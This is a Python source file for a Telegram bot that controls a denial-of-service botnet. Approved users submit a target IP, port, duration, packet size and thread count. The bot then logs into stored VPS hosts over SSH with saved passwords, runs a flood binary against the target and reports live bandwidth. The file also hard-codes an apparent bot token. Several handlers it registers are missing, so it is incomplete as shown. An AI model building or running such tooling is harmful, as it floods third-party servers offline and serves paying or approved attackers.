import os
import time
import logging
import asyncio
import random
import json
from telegram import Update, ReplyKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, CallbackContext, ConversationHandler
import paramiko
from scp import SCPClient
import threading
from pathlib import Path
import psutil  # Add this import for bandwidth monitoring

# Logging Configuration
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
)

# Bot Configuration
TELEGRAM_BOT_TOKEN = '8456555786:AAF-S66Z4gMsBrzwHn0plN63sGNk3Y__XNY'
OWNER_USERNAME = "@LASTWISHES0"
ADMIN_IDS = [6882674372]  # Admin user IDs
APPROVED_USERS = set()  # Approved users who can use the bot

# VPS Configuration
VPS_FILE = "vps.txt"
BINARY_NAME = "raja"
BINARY_PATH = f"/home/master/{BINARY_NAME}"
VPS_LIST = []

# Attack Configuration
MAX_DURATION = 60
MAX_THREADS = 1800
MAX_PACKET_SIZE = 1024  # Maximum packet size in bytes

# Track running attacks
running_attacks = {}
vps_attack_status = {}  # Track which VPS are actively attacking
vps_bandwidth_usage = {}  # Track bandwidth usage per VPS
vps_bandwidth_history = {}  # Track bandwidth history for rate calculation

# Keyboards
main_keyboard = [
    ['/start', '/attack'],
    ['/vps_status', '/upload_binary'],
    ['/approve_member', '/members', '/remove_member'],
    ['/showthread', '/maxpacket', '/bandwidth']
]
main_markup = ReplyKeyboardMarkup(main_keyboard, resize_keyboard=True)

admin_keyboard = [
    ['/start', '/attack'],
    ['/vps_status', '/upload_binary'],
    ['/add_vps', '/remove_vps'],
    ['/approve_member', '/members', '/remove_member'],
    ['/showthread', '/maxthread', '/maxpacket', '/bandwidth']
]
admin_markup = ReplyKeyboardMarkup(admin_keyboard, resize_keyboard=True)

# Conversation States
GET_ATTACK_ARGS = 1
GET_VPS_INFO = 2
GET_VPS_TO_REMOVE = 3
GET_USER_TO_APPROVE = 4
GET_USER_TO_REMOVE = 5
GET_MAX_THREADS = 6
GET_MAX_PACKET = 7

def format_bandwidth(bytes_value):
    """Format bandwidth in appropriate units (B/s, KB/s, MB/s, GB/s)"""
    if bytes_value < 1024:
        return f"{bytes_value:.2f} B/s"
    elif bytes_value < 1024 * 1024:
        return f"{bytes_value / 1024:.2f} KB/s"
    elif bytes_value < 1024 * 1024 * 1024:
        return f"{bytes_value / (1024 * 1024):.2f} MB/s"
    else:
        return f"{bytes_value / (1024 * 1024 * 1024):.2f} GB/s"

def format_data_size(bytes_value):
    """Format data size in appropriate units (B, KB, MB, GB)"""
    if bytes_value < 1024:
        return f"{bytes_value:.2f} B"
    elif bytes_value < 1024 * 1024:
        return f"{bytes_value / 1024:.2f} KB"
    elif bytes_value < 1024 * 1024 * 1024:
        return f"{bytes_value / (1024 * 1024):.2f} MB"
    else:
        return f"{bytes_value / (1024 * 1024 * 1024):.2f} GB"

def get_bandwidth_rate(vps_ip):
    """Calculate current bandwidth rate for a VPS"""
    if vps_ip not in vps_bandwidth_history or len(vps_bandwidth_history[vps_ip]) < 2:
        return 0, 0  # upload_rate, download_rate
    
    history = vps_bandwidth_history[vps_ip]
    if len(history) < 2:
        return 0, 0
    
    # Get the two most recent measurements
    current = history[-1]
    previous = history[-2]
    
    time_diff = current['timestamp'] - previous['timestamp']
    if time_diff <= 0:
        return 0, 0
    
    upload_rate = (current['upload'] - previous['upload']) / time_diff
    download_rate = (current['download'] - previous['download']) / time_diff
    
    return upload_rate, download_rate

def monitor_vps_bandwidth(vps_ip, username, password, attack_id, duration):
    """Monitor bandwidth usage for a VPS during attack"""
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(vps_ip, username=username, password=password, timeout=10)
        
        # Initialize bandwidth history
        vps_bandwidth_history[vps_ip] = []
        
        start_time = time.time()
        while time.time() - start_time < duration + 5:
            try:
                # Get network statistics from VPS
                stdin, stdout, stderr = ssh.exec_command("cat /proc/net/dev", timeout=5)
                network_data = stdout.read().decode()
                
                # Parse network data to calculate bandwidth
                lines = network_data.strip().split('\n')
                total_rx = 0
                total_tx = 0
                
                for line in lines[2:]:  # Skip header lines
                    parts = line.split()
                    if len(parts) >= 10:
                        total_rx += int(parts[1])  # Receive bytes
                        total_tx += int(parts[9])  # Transmit bytes
                
                # Store bandwidth data
                current_time = time.time()
                vps_bandwidth_usage[vps_ip] = {
                    "upload": total_tx,
                    "download": total_rx, 
                    "last_update": current_time,
                    "attack_id": attack_id
                }
                
                # Store in history for rate calculation
                vps_bandwidth_history[vps_ip].append({
                    'timestamp': current_time,
                    'upload': total_tx,
                    'download': total_rx
                })
                
                # Keep only last 10 measurements to prevent memory issues
                if len(vps_bandwidth_history[vps_ip]) > 10:
                    vps_bandwidth_history[vps_ip] = vps_bandwidth_history[vps_ip][-10:]
                
                time.sleep(2)  # Update every 2 seconds
                
            except Exception as e:
                logging.error(f"Bandwidth monitoring error on {vps_ip}: {str(e)}")
                continue
                
    except Exception as e:
        logging.error(f"SSH connection failed for bandwidth monitoring on {vps_ip}: {str(e)}")
    finally:
        if ssh:
            try:
                ssh.close()
            except:
                pass

def load_vps():
    """Load VPS list from file"""
    global VPS_LIST
    VPS_LIST = []
    if os.path.exists(VPS_FILE):
        with open(VPS_FILE, 'r') as f:
            for line in f.readlines():
                line = line.strip()
                if line and len(line.split(',')) == 3:
                    VPS_LIST.append(line.split(','))

def save_vps():
    """Save VPS list to file"""
    with open(VPS_FILE, 'w') as f:
        for vps in VPS_LIST:
            f.write(','.join(vps) + '\n')

def load_approved_users():
    """Load approved users from file"""
    global APPROVED_USERS
    if os.path.exists("approved_users.txt"):
        with open("approved_users.txt", 'r') as f:
            for line in f.readlines():
                user_id = line.strip()
                if user_id:
                    APPROVED_USERS.add(int(user_id))

def save_approved_users():
    """Save approved users to file"""
    with open("approved_users.txt", 'w') as f:
        for user_id in APPROVED_USERS:
            f.write(f"{user_id}\n")

def is_admin(update: Update):
    """Check if user is admin"""
    return update.effective_user.id in ADMIN_IDS

def is_approved(update: Update):
    """Check if user is approved"""
    return update.effective_user.id in APPROVED_USERS or is_admin(update)

async def start(update: Update, context: CallbackContext):
    """Start command handler"""
    user = update.effective_user
    
    if is_admin(update):
        await update.message.reply_text(
            f"👑 *Admin Panel*\n\n"
            f"Welcome {user.first_name}!\n\n"
            f"Available commands:\n"
            f"• /attack - Start attack on target\n"
            f"• /add_vps - Add new VPS\n"
            f"• /remove_vps - Remove VPS\n"
            f"• /vps_status - Check VPS status\n"
            f"• /upload_binary - Upload binary to all VPS\n"
            f"• /approve_member - Approve new member\n"
            f"• /remove_member - Remove member\n"
            f"• /members - Show approved members\n"
            f"• /running - Show running attacks\n"
            f"• /maxthread - Set max threads\n"
            f"• /maxpacket - Set max packet size\n"
            f"• /showthread - Show current limits\n"
            f"• /bandwidth - Show live bandwidth usage",
            parse_mode='Markdown',
            reply_markup=admin_markup
        )
    elif is_approved(update):
        await update.message.reply_text(
            f"🤖 *Attack Bot*\n\n"
            f"Welcome {user.first_name}!\n\n"
            f"Available commands:\n"
            f"• /attack - Start attack on target\n"
            f"• /vps_status - Check VPS status\n"
            f"• /running - Show running attacks\n"
            f"• /showthread - Show current limits\n"
            f"• /bandwidth - Show live bandwidth usage",
            parse_mode='Markdown',
            reply_markup=main_markup
        )
    else:
        await update.message.reply_text(
            "❌ *You are not approved to use this bot!*\n\n"
            "Please contact admin for approval.",
            parse_mode='Markdown'
        )

async def show_bandwidth_usage(update: Update, context: CallbackContext):
    """Show current bandwidth usage for all VPS with live rates"""
    if not is_approved(update):
        await update.message.reply_text("❌ You are not approved to use this command!")
        return
    
    if not vps_bandwidth_usage:
        await update.message.reply_text("📊 No bandwidth data available. Start an attack to see usage.")
        return
    
    message = "📊 *Live Bandwidth Usage*\n\n"
    total_upload = 0
    total_download = 0
    total_upload_rate = 0
    total_download_rate = 0
    active_vps = 0
    
    for vps_ip, usage_data in vps_bandwidth_usage.items():
        if time.time() - usage_data["last_update"] < 30:  # Only show recent data (last 30 seconds)
            # Calculate current bandwidth rates
            upload_rate, download_rate = get_bandwidth_rate(vps_ip)
            
            message += f"🖥️ *{vps_ip}*\n"
            message += f"   📤 Upload: {format_data_size(usage_data['upload'])} ({format_bandwidth(upload_rate)})\n"
            message += f"   📥 Download: {format_data_size(usage_data['download'])} ({format_bandwidth(download_rate)})\n"
            message += f"   ⏰ Last Update: {int(time.time() - usage_data['last_update'])}s ago\n\n"
            
            total_upload += usage_data["upload"]
            total_download += usage_data["download"]
            total_upload_rate += upload_rate
            total_download_rate += download_rate
            active_vps += 1
    
    if active_vps > 0:
        message += f"**📈 TOTAL ({active_vps} VPS)**\n"
        message += f"📤 Total Upload: {format_data_size(total_upload)}\n"
        message += f"📥 Total Download: {format_data_size(total_download)}\n"
        message += f"🌐 Total Data: {format_data_size(total_upload + total_download)}\n"
        message += f"⚡ Current Rate: {format_bandwidth(total_upload_rate + total_download_rate)}"
    else:
        message = "📊 No active bandwidth data available."
    
    await update.message.reply_text(message, parse_mode='Markdown')

async def attack_start(update: Update, context: CallbackContext):
    """Start attack conversation"""
    if not is_approved(update):
        await update.message.reply_text("❌ You are not approved to use this command!")
        return ConversationHandler.END
    
    if not VPS_LIST:
        await update.message.reply_text("❌ No VPS configured! Please add VPS first.")
        return ConversationHandler.END
    
    await update.message.reply_text(
        "⚠️ *Enter attack parameters:*\n\n"
        "Format: `<ip> <port> <duration> <packet_size> <threads>`\n\n"
        f"Max duration: {MAX_DURATION} seconds\n"
        f"Max packet size: {MAX_PACKET_SIZE} bytes\n"
        f"Max threads: {MAX_THREADS}",
        parse_mode='Markdown'
    )
    return GET_ATTACK_ARGS

async def attack_input(update: Update, context: CallbackContext):
    """Handle attack input and start attack on all VPS"""
    args = update.message.text.split()
    
    if len(args) not in [4, 5]:
        await update.message.reply_text(
            "❌ Invalid format! Use: <ip> <port> <duration> <packet_size> [threads]"
        )
        return ConversationHandler.END
    
    ip = args[0]
    port = args[1]
    duration_str = args[2]
    packet_size_str = args[3]
    threads_str = args[4] if len(args) > 4 else "1000"  # Default threads
    
    try:
        duration = int(duration_str)
        packet_size = int(packet_size_str)
        threads = int(threads_str)
        
        if duration > MAX_DURATION:
            await update.message.reply_text(f"❌ Duration exceeds maximum ({MAX_DURATION}s)")
            return ConversationHandler.END
            
        if packet_size > MAX_PACKET_SIZE:
            await update.message.reply_text(f"❌ Packet size exceeds maximum ({MAX_PACKET_SIZE} bytes)")
            return ConversationHandler.END
            
        if threads > MAX_THREADS:
            await update.message.reply_text(f"❌ Threads exceed maximum ({MAX_THREADS})")
            return ConversationHandler.END
            
    except ValueError:
        await update.message.reply_text("❌ Duration, packet size and threads must be numbers!")
        return ConversationHandler.END
    
    # Check if attack is already running on this target
    target_key = f"{ip}:{port}"
    if target_key in running_attacks:
        await update.message.reply_text("⚠️ Attack already running on this target!")
        return ConversationHandler.END
    
    # Initialize VPS attack status tracking for this attack
    attack_id = f"{target_key}-{time.time()}"
    vps_attack_status[attack_id] = {
        'active_vps': set(),
        'inactive_vps': set(),
        'failed_vps': set()
    }
    
    # Start attack on all VPS
    running_attacks[attack_id] = {
        'target': target_key,
        'start_time': time.time(),
        'duration': duration,
        'vps_count': len(VPS_LIST),
        'packet_size': packet_size,
        'threads': threads
    }
    
    # Send attack started message
    start_msg = await update.message.reply_text(
        f"🔥 *Attack Started!*\n\n"
        f"🎯 Target: `{ip}:{port}`\n"
        f"⏰ Duration: {duration}s\n"
        f"📦 Packet Size: {packet_size} bytes\n"
        f"🧵 Threads: {threads}\n"
        f"🖥️ VPS: {len(VPS_LIST)} servers\n"
        f"⚡ Power: {threads * len(VPS_LIST)} total threads\n\n"
        f"📊 Bandwidth monitoring started...",
        parse_mode='Markdown'
    )
    
    # Calculate threads per VPS
    threads_per_vps = threads
    
    # Start attack on each VPS in separate threads
    for i, vps in enumerate(VPS_LIST):
        vps_ip, username, password = vps
        
        # Start bandwidth monitoring for this VPS
        threading.Thread(
            target=monitor_vps_bandwidth,
            args=(vps_ip, username, password, attack_id, duration),
            daemon=True
        ).start()
        
        # Start attack
        threading.Thread(
            target=_run_attack_on_vps,
            args=(vps, ip, port, duration, threads_per_vps, packet_size, i+1, attack_id, update, context),
            daemon=True
        ).start()
    
    # Send periodic bandwidth updates
    asyncio.create_task(send_bandwidth_updates(update, context, attack_id, duration))
    
    return ConversationHandler.END

async def send_bandwidth_updates(update, context, attack_id, duration):
    """Send periodic bandwidth updates during attack"""
    start_time = time.time()
    update_count = 0
    
    while time.time() - start_time < duration + 10:
        if attack_id not in running_attacks:
            break
            
        # Prepare bandwidth report
        message = f"📊 *Live Bandwidth Update #{update_count + 1}*\n\n"
        total_upload = 0
        total_download = 0
        total_upload_rate = 0
        total_download_rate = 0
        active_vps_count = 0
        
        for vps_ip, usage_data in vps_bandwidth_usage.items():
            if usage_data.get("attack_id") == attack_id:
                if time.time() - usage_data["last_update"] < 10:  # Only recent data
                    # Calculate current bandwidth rates
                    upload_rate, download_rate = get_bandwidth_rate(vps_ip)
                    
                    message += f"🖥️ {vps_ip}:\n"
                    message += f"   📤 {format_bandwidth(upload_rate)} | 📥 {format_bandwidth(download_rate)}\n"
                    message += f"   📊 {format_data_size(usage_data['upload'])} | {format_data_size(usage_data['download'])}\n\n"
                    
                    total_upload += usage_data["upload"]
                    total_download += usage_data["download"]
                    total_upload_rate += upload_rate
                    total_download_rate += download_rate
                    active_vps_count += 1
        
        if active_vps_count > 0:
            elapsed = int(time.time() - start_time)
            remaining = max(0, duration - elapsed)
            
            message += f"**📈 TOTAL ({active_vps_count} VPS)**\n"
            message += f"⚡ Current Rate: {format_bandwidth(total_upload_rate + total_download_rate)}\n"
            message += f"📤 Total Upload: {format_data_size(total_upload)}\n"
            message += f"📥 Total Download: {format_data_size(total_download)}\n"
            message += f"🌐 Total Data: {format_data_size(total_upload + total_download)}\n"
            message += f"⏱️ Time: {elapsed}s / {duration}s ({(elapsed/duration)*100:.1f}%)\n"
            message += f"⏳ Remaining: {remaining}s"
            
            try:
                await context.bot.send_message(
                    chat_id=update.effective_chat.id,
                    text=message,
                    parse_mode='Markdown'
                )
                update_count += 1
            except Exception as e:
                logging.error(f"Error sending bandwidth update: {e}")
        
        await asyncio.sleep(10)  # Send update every 10 seconds

def _run_attack_on_vps(vps, ip, port, duration, threads, packet_size, vps_num, attack_id, update, context):
    """Run attack on a single VPS"""
    vps_ip, username, password = vps
    
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(vps_ip, username=username, password=password, timeout=10)
        
        # Set keepalive to prevent connection drops
        transport = ssh.get_transport()
        transport.set_keepalive(30)
        
        # Execute attack command with packet size if specified
        if packet_size > 0:
            command = f"{BINARY_PATH} {ip} {port} {duration} {threads} {packet_size}"
        else:
            command = f"{BINARY_PATH} {ip} {port} {duration} {threads}"
            
        stdin, stdout, stderr = ssh.exec_command(command, timeout=duration + 10)
        
        # Mark this VPS as active
        vps_attack_status[attack_id]['active_vps'].add(vps_ip)
        if vps_ip in vps_attack_status[attack_id]['inactive_vps']:
            vps_attack_status[attack_id]['inactive_vps'].remove(vps_ip)
        
        logging.info(f"Attack started on VPS {vps_num} ({vps_ip})")
        
        # Wait for command to complete or timeout
        start_time = time.time()
        while time.time() - start_time < duration + 10:
            if stdout.channel.exit_status_ready():
                break
            time.sleep(1)
            
        logging.info(f"Attack finished on VPS {vps_num} ({vps_ip})")
        
    except Exception as e:
        logging.error(f"SSH error on VPS {vps_num} ({vps_ip}): {str(e)}")
        # Mark this VPS as failed
        vps_attack_status[attack_id]['failed_vps'].add(vps_ip)
        if vps_ip in vps_attack_status[attack_id]['active_vps']:
            vps_attack_status[attack_id]['active_vps'].remove(vps_ip)
    finally:
        if ssh:
            try:
                ssh.close()
            except:
                pass
        
        # Remove from running attacks when all VPS are done
        _check_attack_completion(attack_id, update, context)

def _check_attack_completion(attack_id, update, context):
    """Check if attack is completed and send message"""
    attack_info = running_attacks.get(attack_id)
    if not attack_info:
        return
        
    elapsed = time.time() - attack_info['start_time']
    if elapsed >= attack_info['duration'] + 10:  # Add buffer time
        if attack_id in running_attacks:
            # Get VPS status for this attack
            vps_status = vps_attack_status.get(attack_id, {})
            active_count = len(vps_status.get('active_vps', set()))
            inactive_count = len(vps_status.get('inactive_vps', set()))
            failed_count = len(vps_status.get('failed_vps', set()))
            
            # Calculate final bandwidth usage
            total_upload = 0
            total_download = 0
            for vps_ip, usage_data in vps_bandwidth_usage.items():
                if usage_data.get("attack_id") == attack_id:
                    total_upload += usage_data["upload"]
                    total_download += usage_data["download"]
            
            del running_attacks[attack_id]
            if attack_id in vps_attack_status:
                del vps_attack_status[attack_id]
            
            # Send completion message with VPS status and bandwidth
            status_message = f"✅ *Attack Completed!*\n\n" \
                           f"🎯 Target: `{attack_info['target']}`\n" \
                           f"⏰ Duration: {attack_info['duration']}s\n" \
                           f"🧵 Threads: {attack_info['threads']}\n" \
                           f"📦 Packet Size: {attack_info['packet_size']} bytes\n" \
                           f"🖥️ VPS Status:\n" \
                           f"  🟢 Active: {active_count}\n" \
                           f"  🔴 Failed: {failed_count}\n" \
                           f"  ⚪ Inactive: {inactive_count}\n\n" \
                           f"📊 *Bandwidth Usage:*\n" \
                           f"📤 Total Upload: {format_data_size(total_upload)}\n" \
                           f"📥 Total Download: {format_data_size(total_download)}\n" \
                           f"🌐 Total Data: {format_data_size(total_upload + total_download)}"
            
            asyncio.run_coroutine_threadsafe(
                context.bot.send_message(
                    chat_id=update.effective_chat.id,
                    text=status_message,
                    parse_mode='Markdown'
                ),
                context.bot.application.event_loop
            )

# ... (rest of your existing functions like show_running_attacks, main, etc.)

async def show_running_attacks(update: Update, context: CallbackContext):
    """Show currently running attacks with VPS status and bandwidth"""
    if not running_attacks:
        await update.message.reply_text("ℹ️ No attacks currently running")
        return
    
    message = "🔥 *Currently Running Attacks:*\n\n"
    for attack_id, attack_info in running_attacks.items():
        elapsed = int(time.time() - attack_info['start_time'])
        remaining = max(0, attack_info['duration'] - elapsed)
        
        # Get VPS status for this attack
        vps_status = vps_attack_status.get(attack_id, {})
        active_count = len(vps_status.get('active_vps', set()))
        inactive_count = len(vps_status.get('inactive_vps', set()))
        failed_count = len(vps_status.get('failed_vps', set()))
        
        # Calculate current bandwidth usage and rates
        total_upload = 0
        total_download = 0
        total_upload_rate = 0
        total_download_rate = 0
        
        for vps_ip, usage_data in vps_bandwidth_usage.items():
            if usage_data.get("attack_id") == attack_id and time.time() - usage_data["last_update"] < 10:
                total_upload += usage_data["upload"]
                total_download += usage_data["download"]
                
                # Calculate rates
                upload_rate, download_rate = get_bandwidth_rate(vps_ip)
                total_upload_rate += upload_rate
                total_download_rate += download_rate
        
        message += (
            f"🎯 Target: `{attack_info['target']}`\n"
            f"⏱️ Elapsed: {elapsed}s | Remaining: {remaining}s\n"
            f"🧵 Threads: {attack_info['threads']}\n"
            f"📦 Packet Size: {attack_info['packet_size']} bytes\n"
            f"🖥️ VPS Status: 🟢{active_count} 🔴{failed_count} ⚪{inactive_count}\n"
            f"📊 Bandwidth: {format_bandwidth(total_upload_rate + total_download_rate)}\n"
            f"📈 Data: {format_data_size(total_upload + total_download)}\n\n"
        )
    
    await update.message.reply_text(message, parse_mode='Markdown')

def main():
    """Main function"""
    # Load data
    load_vps()
    load_approved_users()
    
    # Create application
    application = Application.builder().token(TELEGRAM_BOT_TOKEN).build()
    
    # Add conversation handlers (keep your existing handlers)
    # ... (your existing conversation handlers)
    
    # Add command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("vps_status", show_vps_status))
    application.add_handler(CommandHandler("upload_binary", upload_binary))
    application.add_handler(CommandHandler("members", show_members))
    application.add_handler(CommandHandler("running", show_running_attacks))
    application.add_handler(CommandHandler("showthread", show_thread_limits))
    application.add_handler(CommandHandler("bandwidth", show_bandwidth_usage))
    
    # Add conversation handlers (your existing ones)
    # ... (your existing conversation handler additions)
    
    # Start bot
    application.run_polling()

if __name__ == '__main__':
    main()